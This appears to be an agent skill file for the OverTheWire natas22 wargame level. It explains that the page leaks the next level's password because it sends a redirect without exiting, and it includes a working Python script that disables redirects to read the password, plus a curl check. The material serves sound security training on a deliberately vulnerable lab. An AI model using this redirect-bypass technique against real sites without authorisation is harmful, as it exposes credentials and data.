---
name: natas-22
description: >-
  Use when solving OverTheWire natas22: given natas22 credentials, request
  ?revelio with redirects disabled since the non-admin Location redirect doesn't
  stop the script from printing the password, and print natas23's password.
---
# natas22

Solve OverTheWire **natas22** and print **natas23's** password.

## Weakness

With the `revelio` GET parameter set, non-admins get a `header("Location: /")`
redirect, but the script **does not `exit()`** after sending that header, so the
password is still written into the response body. A browser would silently follow
the redirect and never show it; just request the page with redirects **disabled**
and read the body.

## Approach

Request `/?revelio=1` with HTTP redirects turned off, then pull natas23's password
out of the `Password: <pw>` line in the returned body.

## Run

Inputs: natas22 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there.

```bash
python3 solve.py <natas22_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas22_password>")
URL  = 'http://natas22.natas.labs.overthewire.org/?revelio=1'
AUTH = base64.b64encode(f'natas22:{PW}'.encode()).decode()

class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None   # do not follow the Location: / redirect

opener = urllib.request.build_opener(NoRedirect)

def fetch():
    r = urllib.request.Request(URL)
    r.add_header('Authorization', 'Basic ' + AUTH)
    for _ in range(4):                    # retry transient drops (IPS on path)
        try:
            return opener.open(r, timeout=15).read().decode(errors='replace')
        except urllib.error.HTTPError as e:
            return e.read().decode(errors='replace')
        except Exception:
            pass
    return ''

body = fetch()
m = re.search(r'Password:\s*([^\s<]+)', body)
print(m.group(1) if m else 'NOT FOUND')
```

## Verify

Confirm the recovered password authenticates to natas23 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas23:<printed_password>" \
  http://natas23.natas.labs.overthewire.org/
```
